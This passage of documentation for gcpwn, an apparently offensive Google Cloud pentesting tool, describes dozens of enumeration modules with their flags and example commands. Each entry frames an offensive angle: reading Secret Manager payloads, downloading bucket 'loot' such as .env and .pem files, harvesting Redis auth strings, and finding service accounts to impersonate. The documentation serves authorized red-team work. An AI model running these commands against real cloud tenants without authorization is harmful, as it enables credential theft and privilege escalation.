- **What It Does:** Enumerates Cloud Bigtable instances, tables, backups (swept across all clusters), and authorized views via the admin v2 clients (read-only); the offensive angle is mapping data stores plus recoverable backups and probing instance/table permissions.
- **Key Flags:** Component selectors `--instances` / `--tables` / `--backups` / `--authorized-views` (tables/backups nest under instances, authorized-views under tables; default: all); `--iam` (TestIamPermissions on instances and tables), `--get`, `--debug`. Run `modules run enum_bigtable -h` for full options.
- **Example:**
  ```bash
  modules run enum_bigtable --instances --tables --backups --iam
  gcpwn --module enum_bigtable --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --instances --tables --backups --iam
  ```

#### `enum_cloudbuild`

- **Service Group:** `Cloud Build`
- **What It Does:** Enumerates Cloud Build triggers, recent builds, and repository connections across regions. Build/trigger configs expose the service account builds run as and often leak secrets/source in build steps, which the `--download` build/step summaries capture for review.
- **Key Flags:** Component selectors `--triggers` / `--builds` / `--connections`; manual ids `--trigger-ids` / `--build-ids` / `--connection-ids`; region scope `--all-regions` | `--regions-list` | `--regions-file`; `--page-size` (builds); `--get`; `--iam` (connections only); `--download [build]` with `--download-limit`. Run `modules run enum_cloudbuild -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudbuild --builds --all-regions --download --download-limit 20
  gcpwn --module enum_cloudbuild --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --builds --all-regions --download --download-limit 20
  ```

#### `enum_cloudcomposer`

- **Service Group:** `Cloud Composer`
- **What It Does:** Read-only enumeration of Cloud Composer (managed Airflow) environments per region. Environment configs reveal the runtime service account, GKE/network wiring, and Airflow settings; `--download` writes each environment's config to disk for offense review.
- **Key Flags:** Component selector `--environments`; region scope `--all-regions` (wildcard `-`) | `--regions-list` | `--regions-file`; `--get`; `--download`. Run `modules run enum_cloudcomposer -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudcomposer --environments --regions-list us-central1 --download
  gcpwn --module enum_cloudcomposer --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --environments --regions-list us-central1 --download
  ```

#### `enum_cloudcompute_lb`

- **Service Group:** `Compute`
- **What It Does:** Enumerates Compute Engine load-balancing surfaces — backend buckets/services, forwarding rules, URL maps, and target proxies. The offensive angle is discovering public-facing entry points and how front-end rules map to back-end services.
- **Key Flags:** Region scope `--all-regions` | `--regions-list` | `--regions-file`; `--get`, `--iam`, `--threads` (parallelism). Run `modules run enum_cloudcompute_lb -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudcompute_lb --all-regions --iam
  gcpwn --module enum_cloudcompute_lb --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --all-regions --iam
  ```

#### `enum_cloudcompute_network`

- **Service Group:** `Compute`
- **What It Does:** Enumerates Compute Engine networking — VPC networks, subnetworks, firewall rules, routers/NAT, VPN gateways/tunnels, peerings, and interconnect attachments. The offensive angle is mapping reachability and exposed surfaces (open firewall rules, external IPs) across the environment.
- **Key Flags:** Region scope `--all-regions` | `--regions-list` | `--regions-file`; `--get`, `--iam`, `--threads` (parallelism). Run `modules run enum_cloudcompute_network -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudcompute_network --all-regions --iam --threads 5
  gcpwn --module enum_cloudcompute_network --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --all-regions --iam
  ```

#### `enum_cloudcompute_resources`

- **Service Group:** `Compute`
- **What It Does:** Enumerates the core Compute Engine resource plane — projects, instances, disks, images, snapshots, machine images, node groups, reservations, and instance groups. The offensive angle is that each instance exposes its attached service account and metadata, and you can pull serial-port output or take a screenshot of a running VM.
- **Key Flags:** Broad scope `--all-regions` / `--all-zones`; targeted `--regions-list` / `--zones-list` (+ `-file` variants); `--instance-names` / `--instance-names-file` (instance targeting); `--get`, `--iam`; artifact capture `--download-serial` (serial console output) and `--take-screenshot`; `--output`. Run `modules run enum_cloudcompute_resources -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudcompute_resources --all-zones --iam --get --download-serial
  gcpwn --module enum_cloudcompute_resources --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --all-zones --iam --get
  ```

#### `enum_clouddns`

- **Service Group:** `Cloud DNS`
- **What It Does:** Enumerates Cloud DNS managed zones (project-scoped) and their record sets. Record sets map internal hostnames/IPs and can surface dangling records for subdomain takeover; `--download` writes per-zone CSV-style record files.
- **Key Flags:** Component selectors `--zones` / `--record_sets`; manual `--zone-names`; `--record-type` filter (A/CNAME/TXT); `--get`; `--iam` (zones); `--download`. Run `modules run enum_clouddns -h` for full options.
- **Example:**
  ```bash
  modules run enum_clouddns --zones --record_sets --record-type A --download
  gcpwn --module enum_clouddns --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --zones --record_sets --record-type A --download
  ```

#### `enum_cloudfunctions`

- **Service Group:** `Cloud Functions`
- **What It Does:** Enumerates Cloud Functions (v1/v2) across regions, capturing each function's runtime service account, HTTPS trigger URL, and state. `--download` pulls the deployed source bundle, `--external-curl` probes function URLs for anonymous invocation.
- **Key Flags:** Component selector `--functions`; manual `--function-names` (with `--version 1|2`); region scope `--v1-regions` / `--v2-regions` / `--v1v2-regions` | `--regions-list` | `--regions-file`; `--get`; `--iam`; `--download` (source bundles, `--output` dir); `--external-curl`. Run `modules run enum_cloudfunctions -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudfunctions --functions --v1v2-regions --download --external-curl
  gcpwn --module enum_cloudfunctions --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --functions --v1v2-regions --download --external-curl
  ```

#### `enum_cloudrun`

- **Service Group:** `Cloud Run`
- **What It Does:** Enumerates Cloud Run services and jobs across regions, exposing each workload's runtime service account and trigger URL. `--download` lists+gets service revisions and writes their ENV YAML (`run.revisions.list`/`get`), which frequently leaks secrets and config.
- **Key Flags:** Component selectors `--services` / `--jobs`; manual `--service-ids` / `--job-ids`; region scope `--all-regions` | `--regions-list` | `--regions-file`; `--get`; `--iam` (services and jobs); `--download` (revision ENV YAML). Run `modules run enum_cloudrun -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudrun --services --jobs --all-regions --download
  gcpwn --module enum_cloudrun --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --services --jobs --all-regions --download
  ```

#### `enum_cloudsql`

- **Service Group:** `Cloud SQL`
- **What It Does:** Enumerates Cloud SQL instances (project-scoped) and their databases and users, plus post-processed connection and config views over cached instances. Surfaces DB users, public-IP/authorized-network exposure, and connection details for direct database access.
- **Key Flags:** Component selectors `--instances` / `--databases` / `--users`; view flags `--connections` / `--configs`; manual `--instance-names`; `--get`. Run `modules run enum_cloudsql -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudsql --instances --databases --users --connections --configs
  gcpwn --module enum_cloudsql --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --instances --databases --users --connections --configs
  ```

#### `enum_cloudstorage`

- **Service Group:** `Cloud Storage`
- **What It Does:** Enumerates Cloud Storage HMAC keys, buckets, and their blobs (standard API or HMAC/XML access mode), and can download blob contents. HMAC key secrets and bucket contents are prime loot; recovered HMAC credentials enable S3-compatible bucket access outside normal IAM.
- **Key Flags:** Component selectors `--hmac_keys` / `--buckets` / `--blobs`; manual `--access-keys` / `--bucket-names` / `--blob-names`(`-file`); HMAC access via `--access-id` + `--hmac-secret` (and `--list-hmac-secrets`); `--get`; `--iam` (buckets); `--download` with `--output` / `--file-size` / `--good-regex` / `--time-limit` / `--threads`. Run `modules run enum_cloudstorage -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudstorage --buckets --blobs --download --good-regex '.*\.(env|json|pem)$' --output loot/
  gcpwn --module enum_cloudstorage --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --buckets --blobs --download --good-regex '.*\.(env|json|pem)$' --output loot/
  ```

#### `enum_cloudtasks`

- **Service Group:** `Cloud Tasks`
- **What It Does:** Enumerates Cloud Tasks queues and the tasks within them per project+location, with optional download of each HTTP/App Engine task's request payload; the offensive angle is that tasks carry target URLs, headers, bodies, and the OIDC/OAuth service account a queue dispatches requests as.
- **Key Flags:** Component selectors `--queues` / `--tasks` (tasks nest under queues); region scope `--all-regions` | `--regions-list` | `--regions-file`; `--get`, `--iam`, `--download` (task request bodies to loot), `--output`; manual `--queue-ids` / `--queue-ids-file`. Run `modules run enum_cloudtasks -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudtasks --queues --tasks --all-regions --iam --download
  gcpwn --module enum_cloudtasks --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --queues --tasks --all-regions --iam
  ```

#### `enum_firestore`

- **Service Group:** `Firestore`
- **What It Does:** Enumerates Firestore databases and top-level collections (and optionally security-rules metadata) for the current project, and can download collection documents. Exposes app data and rule misconfigurations that may permit unauthorized reads/writes.
- **Key Flags:** component selectors `--databases`/`--collections` (default: all), `--rules` (security rules metadata), manual `--database-ids`/`--database-ids-file`, `--download` (fetch collection documents; implies `--collections`), `--download-limit N` (0 = unlimited), `--get`, `-v/--debug`. Run `modules run enum_firestore -h` for full options.
- **Example:**
  ```bash
  modules run enum_firestore --databases --rules --get
  gcpwn --module enum_firestore --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --databases --rules --get
  ```

#### `enum_gke`

- **Service Group:** `GKE`
- **What It Does:** Enumerates GKE (Container API) clusters and their node pools per location. Reveals cluster config and the node-pool service accounts / metadata that are common Kubernetes-to-GCP privilege-escalation footholds.
- **Key Flags:** component selectors `--clusters`/`--node-pools` (default: all), region scope `--all-regions` | `--regions-list <csv>` | `--regions-file <file>`, manual `--cluster-names` (LOCATION/CLUSTER_ID or full name) / `--node-pool-names`, `--get`, `-v/--debug`. Run `modules run enum_gke -h` for full options.
- **Example:**
  ```bash
  modules run enum_gke --clusters --node-pools --regions-list us-central1
  gcpwn --module enum_gke --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --clusters --node-pools --regions-list us-central1
  ```

#### `enum_iam`

- **Service Group:** `IAM`
- **What It Does:** Enumerates IAM service accounts (and per-SA keys), custom roles (project AND resolved-org scope), and Workload Identity Federation pools/providers — the SA principals and keys here are prime targets for impersonation/key theft, and WIF providers reveal external trust relationships. Optionally runs TestIamPermissions on service accounts.
- **Key Flags:** component selectors `--service-accounts`/`--custom-roles`/`--pools`/`--providers` (default all); manual ids `--sa-account-names` (`projects/<pid>/serviceAccounts/<email>`), `--role-names`/`--role-names-file`; `--project`/`--org` to scope custom-role enumeration; `--iam` (TestIamPermissions on SAs); `--get` (fetch full SA keys / role definitions); `-v/--debug`. Run `modules run enum_iam -h` for full options.
- **Example:**
  ```bash
  modules run enum_iam --service-accounts --get --iam
  gcpwn --module enum_iam --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --service-accounts --get --iam
  ```

#### `enum_kms`

- **Service Group:** `Cloud KMS`
- **What It Does:** Enumerates the Cloud KMS hierarchy per region: keyrings, then crypto keys, then key versions. Discovered keys plus IAM checks reveal encrypt/decrypt/sign reach, a path to decrypting protected data or escalating via key-level bindings.
- **Key Flags:** Component selectors `--keyrings` / `--keys` / `--versions`; region scope `--all-regions` | `--regions-list` | `--regions-file`; `--get`; `--iam` (keyrings and keys). Run `modules run enum_kms -h` for full options.
- **Example:**
  ```bash
  modules run enum_kms --keyrings --keys --versions --all-regions --iam
  gcpwn --module enum_kms --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --keyrings --keys --versions --all-regions --iam
  ```

#### `enum_memorystore`

- **Service Group:** `Memorystore`
- **What It Does:** Enumerates Memorystore for Redis instances (`redis_v1`) and Redis Clusters (distinct `redis_cluster_v1` API) across regions, capturing host/port, state, and — notably — `auth_enabled` and the actual `auth_string`, exposing usable Redis credentials and reachable endpoints.
- **Key Flags:** component selectors `--instances`/`--clusters` (default both); region scope `--all-regions` | `--regions-list r1,r2` | `--regions-file <file>`; manual ids `--redis-instance-names` (`projects/<pid>/locations/<loc>/instances/<name>`), `--redis-cluster-names` (`LOCATION/CLUSTER_ID` or full path); `--get`; `-v/--debug`. Run `modules run enum_memorystore -h` for full options.
- **Example:**
  ```bash
  modules run enum_memorystore --instances --regions-list us-central1
  gcpwn --module enum_memorystore --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --instances --regions-list us-central1
  ```

#### `enum_gcp_policy_bindings`

- **Service Group:** `Everything`
- **What It Does:** Enumerates IAM allow-policy bindings across already-cached resources (org/folder/project nodes plus per-service resources), capturing raw allow-policy JSON and normalized bindings and rebuilding the principal/member permission view. This is the data that drives who-can-do-what and privilege-escalation analysis.
- **Key Flags:** per-service selectors `--resource-manager`/`--storage`/`--bigquery`/`--functions`/`--compute`/`--service-accounts`/`--secrets`/`--cloud-run`/`--cloud-tasks`/`--artifact-registry`/`--cloud-kms`/`--pubsub`/`--service-directory` (default: all), `--ensure-tree` (auto-run resource discovery if hierarchy missing), scope group `--scope-hierarchy`/`--scope-project <pid>`/`--scope-orphans`, `--no-sync-users`, `-v/--debug`. Run `modules run enum_gcp_policy_bindings -h` for full options.
- **Example:**
  ```bash
  modules run enum_gcp_policy_bindings --ensure-tree
  gcpwn --module enum_gcp_policy_bindings --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --ensure-tree
  ```

#### `enum_pubsub`

- **Service Group:** `Pub/Sub`
- **What It Does:** Enumerates Pub/Sub topics, subscriptions, schemas, and snapshots in a project, recording each resource's KMS key, subscription filters/target topics, and optional TestIamPermissions results. Offensive angle: exposes messaging pipelines and their CMEK bindings, and subscriptions let you identify data flows you may be able to pull or hijack.
- **Key Flags:** Component selectors `--topics`, `--subscriptions`, `--schemas`, `--snapshots` (each with a manual-id arg: `--topic-names`, `--subscription-names`, `--schema-names`, `--snapshot-names`); `--get` for per-resource detail; `--iam` to run TestIamPermissions; `--debug`. Run `modules run enum_pubsub -h` for full options.
- **Example:**
  ```bash
  modules run enum_pubsub --topics --subscriptions --iam
  gcpwn --module enum_pubsub --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --topics --subscriptions --iam
  ```

#### `enum_resources`

- **Service Group:** `Resource Manager`
- **What It Does:** Enumerates the GCP resource hierarchy (organizations, folders, projects) via search plus recursive list calls, building the org/folder/project tree and syncing discovered projects into the workspace. Offensive angle: maps the whole hierarchy for lateral movement/scoping and can brute-force the full TestIamPermissions catalog at org/folder/project scope to inventory your effective permissions.
- **Key Flags:** Component selectors `--organizations`, `--folders`, `--projects`; `--iam` (TestIamPermissions per resource); `--all-permissions` (test the larger permission catalog); `--record-failed-permissions` (force per-permission checks and write reusable failed-permission lists to `scripts/`); `--no-recursive` (skip recursive hierarchy walk); `--get` (fetch details and resolve missing parent names); `--debug`. Run `modules run enum_resources -h` for full options.
- **Example:**
  ```bash
  modules run enum_resources --organizations --folders --projects --iam
  gcpwn --module enum_resources --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --organizations --folders --projects --iam
  ```

#### `enum_secretsmanager`

- **Service Group:** `Secrets`
- **What It Does:** Enumerates Secret Manager secrets and their versions, and can access/exfiltrate the actual secret payloads. Offensive angle: `--values`/`--download` calls AccessSecretVersion to read plaintext credentials, API keys, and other secrets, storing/downloading them locally.
- **Key Flags:** Component selectors `--secrets`, `--versions` (versions auto-enable when values/download requested); `--values` (read secret payloads, sensitive); `--download` (write secret values to local files); `--iam` (TestIamPermissions on secrets and versions); `--get`; `--debug`; reserved `--version-range`. Run `modules run enum_secretsmanager -h` for full options.
- **Example:**
  ```bash
  modules run enum_secretsmanager --secrets --values --download
  gcpwn --module enum_secretsmanager --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --secrets --values --download
  ```

#### `enum_servicedirectory`

- **Service Group:** `Service Directory`
- **What It Does:** Enumerates Service Directory namespaces, services, and endpoints per region, capturing endpoint addresses, ports, and network bindings. Offensive angle: endpoint records reveal internal service network locations (IP/port/network) usable for lateral movement and reconnaissance.
- **Key Flags:** Component selectors `--namespaces`, `--services`, `--endpoints`; region scope `--all-regions` | `--regions-list us-central1,us-east1` | `--regions-file`; `--iam` (TestIamPermissions on namespaces and services; endpoints unsupported); `--get`; `--debug`. Run `modules run enum_servicedirectory -h` for full options.
- **Example:**
  ```bash
  modules run enum_servicedirectory --namespaces --services --endpoints --regions-list us-central1
  gcpwn --module enum_servicedirectory --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --namespaces --services --endpoints --regions-list us-central1
  ```

#### `enum_storagetransfer`

- **Service Group:** `Storage Transfer`
- **What It Does:** Enumerates Storage Transfer Service jobs for a project, capturing job configs and their latest operation. Offensive angle: transfer jobs expose source/sink data movement configurations (e.g. bucket-to-bucket copy paths) useful for data-exfiltration reconnaissance.
- **Key Flags:** Component selector `--transfer-jobs` with manual-id arg `--transfer-job-ids` (short `my-job` or full `projects/PID/transferJobs/my-job`); `--get`; `--download` (reserved, not yet implemented); `--debug`. No `--iam` support. Run `modules run enum_storagetransfer -h` for full options.
- **Example:**
  ```bash
  modules run enum_storagetransfer --transfer-jobs --get
  gcpwn --module enum_storagetransfer --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --transfer-jobs --get
  ```

#### `enum_cloudscheduler`

- **Service Group:** `Cloud Scheduler`
- **What It Does:** Enumerates Cloud Scheduler jobs across locations, capturing each job's target and the service account email it authenticates as. Offensive angle: scheduler jobs run as a service account and fire HTTP/Pub/Sub targets, so a hijacked job can invoke arbitrary endpoints with that SA's identity.
- **Key Flags:** Component selector `--jobs` with manual-id arg `--job-ids` (`LOCATION/JOB_ID` or full name); region/location scope `--all-regions` | `--regions-list us-central1,europe-west1` | `--regions-file`; `--get`; `--debug`. No `--iam` support. Run `modules run enum_cloudscheduler -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudscheduler --jobs --regions-list us-central1
  gcpwn --module enum_cloudscheduler --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --jobs --regions-list us-central1
  ```

#### `enum_cloudworkflows`

- **Service Group:** `Cloud Workflows`
- **What It Does:** Enumerates Cloud Workflows workflows across locations, capturing state, revision, call log level, CMEK key, and the service account each workflow runs as. Offensive angle: a workflow executes as its `service_account`, so control over a workflow yields that SA's identity for privilege escalation/lateral movement.
- **Key Flags:** Component selector `--workflows` with manual-id arg `--workflow-ids` (`LOCATION/WORKFLOW_ID` or full name); region/location scope `--all-regions` | `--regions-list us-central1` | `--regions-file`; `--get`; `--debug`. No `--iam` support. Run `modules run enum_cloudworkflows -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudworkflows --workflows --regions-list us-central1
  gcpwn --module enum_cloudworkflows --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --workflows --regions-list us-central1
  ```

#### `enum_spanner`

- **Service Group:** `Cloud Spanner`
- **What It Does:** Enumerates Cloud Spanner instances and their databases in a project (read-only). Offensive angle: inventories managed relational databases and lets you test IAM permissions against instances/databases to identify data-access opportunities.
- **Key Flags:** Component selectors `--instances` (manual-id `--instance-ids`), `--databases` (manual-id `--database-ids`, `INSTANCE_ID/DATABASE_ID` or full name); `--iam` (TestIamPermissions on instances and databases); `--get`; `--debug`. Run `modules run enum_spanner -h` for full options.
- **Example:**
  ```bash
  modules run enum_spanner --instances --databases --iam
  gcpwn --module enum_spanner --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --instances --databases --iam
  ```

#### `enum_alloydb`

- **Service Group:** `AlloyDB`
- **What It Does:** Enumerates AlloyDB clusters and their instances across locations. Offensive angle: inventories managed PostgreSQL-compatible clusters/instances (and their network/config metadata) for data-access reconnaissance.
- **Key Flags:** Component selectors `--clusters` (manual-id `--cluster-ids`, `LOCATION/CLUSTER_ID`), `--instances` (manual-id `--instance-ids`, `LOCATION/CLUSTER_ID/INSTANCE_ID`); region/location scope `--all-regions` | `--regions-list us-central1` | `--regions-file`; `--get`; `--debug`. No `--iam` support. Run `modules run enum_alloydb -h` for full options.
- **Example:**
  ```bash
  modules run enum_alloydb --clusters --instances --regions-list us-central1
  gcpwn --module enum_alloydb --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --clusters --instances --regions-list us-central1
  ```

#### `enum_orgpolicy`

- **Service Group:** `Organization Policy`
- **What It Does:** Enumerates the Organization Policy constraints in effect on the project (each stored with a rule summary), surfacing which guardrails are set or missing (e.g. whether `iam.disableServiceAccountKeyCreation` or `compute.requireOsLogin` are enforced) to gauge priv-esc opportunities.
- **Key Flags:** `--policies` component selector; `--get`; manual ids `--policy-ids CONSTRAINT` (or full `projects/PROJECT_ID/policies/CONSTRAINT`). Project-scoped, no region flags (`supports_iam=False`). Run `modules run enum_orgpolicy -h` for full options.
- **Example:**
  ```bash
  modules run enum_orgpolicy --policies
  gcpwn --module enum_orgpolicy --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --policies
  ```

#### `enum_asset_inventory`

- **Service Group:** `Cloud Asset Inventory`
- **What It Does:** Runs a single Cloud Asset Inventory `list_assets` scan (RESOURCE + IAM_POLICY) over a project/folder/org scope and fans the results into the shared workspace tables (iam_allow_policies, abstract_tree_hierarchy, service accounts/keys/roles, compute instances, WIF pools/providers) — a force-multiplier that feeds OpenGraph and a fallback when per-service enum is denied but `cloudasset.*` is granted.
- **Key Flags:** `--scope projects/<id>|folders/<id>|organizations/<id>` (default current project); `--asset-types compute.googleapis.com/Instance,...` comma-separated filter; `-v/--debug`. No component/region flags. Run `modules run enum_asset_inventory -h` for full options.
- **Example:**
  ```bash
  modules run enum_asset_inventory --scope organizations/1234567890
  gcpwn --module enum_asset_inventory --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --scope organizations/1234567890
  ```

#### `enum_eventarc`

- **Service Group:** `Eventarc`
- **What It Does:** Enumerates Eventarc triggers per region, capturing each trigger's `service_account` — the identity a trigger invokes its destination as — plus its event filters/destination, surfacing an impersonation/priv-esc target.
- **Key Flags:** `--triggers` component selector; region scope `--all-regions` | `--regions-list us-central1,europe-west1` | `--regions-file <file>`; `--get`; manual ids `--trigger-ids LOCATION/TRIGGER_ID`. Run `modules run enum_eventarc -h` for full options.
- **Example:**
  ```bash
  modules run enum_eventarc --triggers --all-regions
  gcpwn --module enum_eventarc --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --triggers --all-regions
  ```

#### `enum_workstations`

- **Service Group:** `Cloud Workstations`
- **What It Does:** Enumerates Cloud Workstations clusters (regional), then the configs under each cluster and the workstations under each config (nested), capturing each config's `host.gce_instance.service_account` — the identity dev workstations run as and a priv-esc target.
- **Key Flags:** `--clusters` / `--configs` / `--workstations` component selectors (configs/workstations are nested under their parents); region scope `--all-regions` | `--regions-list us-central1` | `--regions-file <file>`; `--iam` (TestIamPermissions on configs/workstations); `--get`. Run `modules run enum_workstations -h` for full options.
- **Example:**
  ```bash
  modules run enum_workstations --clusters --configs --workstations --all-regions --iam
  gcpwn --module enum_workstations --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --clusters --configs --workstations --all-regions --iam
  ```

#### `enum_billing`

- **Service Group:** `Cloud Billing`
- **What It Does:** Lists accessible (global, non-project-scoped) Cloud Billing accounts with a best-effort IAM admin member list per account, plus the current project's billing link/enabled state — surfacing billing admins who can attach/move project billing as a quiet privilege path.
- **Key Flags:** `-v/--debug` only (no component/region/iam flags). Run `modules run enum_billing -h` for full options.
- **Example:**
  ```bash
  modules run enum_billing
  gcpwn --module enum_billing --workspace WORKSPACE_NAME --cred CRED_NAME --current-project
  ```

#### `enum_cloudshell`

- **Service Group:** `Cloud Shell`
- **What It Does:** Fetches the calling principal's (per-user) Cloud Shell environment — SSH public keys, docker image, and host state — and persists it. Cloud Shell has no list API; service-account creds usually return 404/403 (handled gracefully), so this is most useful with user credentials.
- **Key Flags:** `--environment users/me/environments/default` (override the environment resource name); `-v/--debug`. Run `modules run enum_cloudshell -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloudshell
  gcpwn --module enum_cloudshell --workspace WORKSPACE_NAME --cred CRED_NAME --current-project
  ```

#### `enum_logging`

- **Service Group:** `Cloud Logging`
- **What It Does:** Lists the project's log 'groups' — sinks (with their export destination and `writer_identity` SA), log buckets, log names, and log-based metrics — and can optionally download the newest entries per log to JSON, exposing exfil paths (sink writer SAs) and sensitive log content.
- **Key Flags:** `--download` (fetch recent entries instead of just listing) with `--download-limit N` (default 1000, per log), `--logs name1,name2` to target specific logs, `--output <dir>`; `-v/--debug`. Run `modules run enum_logging -h` for full options.
- **Example:**
  ```bash
  modules run enum_logging --download --download-limit 500
  gcpwn --module enum_logging --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --download --download-limit 500
  ```

#### `enum_dataproc`

- **Service Group:** `Dataproc`
- **What It Does:** Enumerates Dataproc clusters and Dataproc Serverless batches per region, capturing the service account each runs as (`gce_cluster_config.service_account` / `execution_config.service_account`) — the impersonation/priv-esc target for jobs submitted to them.
- **Key Flags:** `--clusters` / `--batches` component selectors; region scope `--all-regions` | `--regions-list us-central1,us-east1` | `--regions-file <file>`; `-v/--debug` (components have `supports_get=False`, `supports_iam=False`). Run `modules run enum_dataproc -h` for full options.
- **Example:**
  ```bash
  modules run enum_dataproc --clusters --batches --all-regions
  gcpwn --module enum_dataproc --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --clusters --batches --all-regions
  ```

#### `enum_dataflow`

- **Service Group:** `Dataflow`
- **What It Does:** Enumerates Dataflow jobs per region, capturing each job's worker service account (`environment.service_account_email`) — the identity pipeline workers run as and an impersonation/priv-esc target — along with job type and current state.
- **Key Flags:** `--jobs` component selector; region scope `--all-regions` | `--regions-list us-central1` | `--regions-file <file>`; `-v/--debug` (`supports_get=False`, `supports_iam=False`). Run `modules run enum_dataflow -h` for full options.
- **Example:**
  ```bash
  modules run enum_dataflow --jobs --all-regions
  gcpwn --module enum_dataflow --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --jobs --all-regions
  ```

#### `enum_notebooks`

- **Service Group:** `Vertex AI Workbench`
- **What It Does:** Enumerates Vertex AI Workbench instances (notebooks_v2), capturing each instance's `proxy_uri`, creator, and — the key offensive signal — the run-as service account from `gce_setup.service_accounts[0].email`. A principal who can create/update/SSH/proxy into an instance effectively acts as that SA.
- **Key Flags:** `--instances` (component selector), `--instance-ids LOCATION/INSTANCE_ID` (manual ids), region scope via `--all-regions | --regions-list us-central1,us-east1 | --regions-file <path>`, `--get`, `--iam` (per-instance testIamPermissions). Run `modules run enum_notebooks -h` for full options.
- **Example:**
  ```bash
  modules run enum_notebooks --instances --regions-list us-central1 --iam
  gcpwn --module enum_notebooks --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --instances --regions-list us-central1 --iam
  ```

#### `enum_clouddeploy`

- **Service Group:** `Cloud Deploy`
- **What It Does:** Enumerates Cloud Deploy delivery pipelines and targets (deploy_v1), recording each target's destination runtime (gke/run/anthos/...) and its ExecutionConfig `service_account`. Rollouts run as that SA, so a principal able to modify targets/pipelines gains a deploy-as-SA primitive.
- **Key Flags:** component selectors `--delivery-pipelines` / `--targets`, manual ids `--pipeline-ids LOCATION/PIPELINE_ID` / `--target-ids LOCATION/TARGET_ID`, region scope via `--all-regions | --regions-list us-central1 | --regions-file <path>`, `--get`, `--iam` (per-resource testIamPermissions). Run `modules run enum_clouddeploy -h` for full options.
- **Example:**
  ```bash
  modules run enum_clouddeploy --targets --regions-list us-central1 --iam
  gcpwn --module enum_clouddeploy --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --targets --regions-list us-central1 --iam
  ```

#### `enum_bigquerydatatransfer`

- **Service Group:** `BigQuery Data Transfer`
- **What It Does:** Enumerates BigQuery Data Transfer Service transfer configs (bigquery_datatransfer_v1), surfacing recon-rich metadata: `data_source_id` (what external data is pulled), `destination_dataset_id` (where it lands), `schedule`, and `owner_info.email` (as whom). Reveals cross-system data flows and the owning identity.
- **Key Flags:** `--transfer-configs` (component selector), `--config-ids LOCATION/CONFIG_ID` (manual ids), region scope via `--all-regions | --regions-list us-central1 | --regions-file <path>`, `--get`. No `--iam` (the GAPIC client exposes no testIamPermissions). Run `modules run enum_bigquerydatatransfer -h` for full options.
- **Example:**
  ```bash
  modules run enum_bigquerydatatransfer --transfer-configs --regions-list us-central1 --get
  gcpwn --module enum_bigquerydatatransfer --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --transfer-configs --regions-list us-central1 --get
  ```

#### `enum_serviceusage`

- **Service Group:** `Service Usage`
- **What It Does:** Enumerates the APIs (services) enabled on a project via service_usage_v1 (filter `state:ENABLED`). Foundational recon: tells you which services are reachable — and thus which other enum modules can return data — and which managed services (e.g. cloudfunctions, run) are live and worth probing for SA-impersonation / deploy-as-SA primitives.
- **Key Flags:** `--services` (component selector). Project-scoped (no region flags). No `--get` / `--iam` (`supports_get=False`, `supports_iam=False`). Run `modules run enum_serviceusage -h` for full options.
- **Example:**
  ```bash
  modules run enum_serviceusage --services
  gcpwn --module enum_serviceusage --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --services
  ```
### Workspace Enumeration Modules

These run once (tenant-scoped). A service account needs **domain-wide delegation**; set the admin subject via the `workspace_admin_subject` config (`configs set workspace_admin_subject admin@your-domain.com`) or `--impersonate`.


#### `enum_cloud_identity`

- **Service Group:** `Google Workspace`
- **What It Does:** Enumerates Google Workspace / Cloud Identity groups, their memberships (optionally transitive), and Directory API users for a tenant. Maps group membership and identities that feed IAM group-based bindings and lateral-movement paths.
- **Key Flags:** component selectors `--groups`/`--memberships`/`--users` (default: all), tenant scope `--customer-id C...`/`--org-id <numeric>`/`--parent customers/C...`, `--query` (groups.search) / `--filter` (groups.list), `--transitive` (nested memberships), `--view FULL|BASIC`, `--page-size`, `--directory-customer`, `--impersonate <admin@domain>` (SA domain-wide delegation), `--get`, `-v/--debug`. Run `modules run enum_cloud_identity -h` for full options.
- **Example:**
  ```bash
  modules run enum_cloud_identity --groups --memberships --customer-id C0xxxxxxx
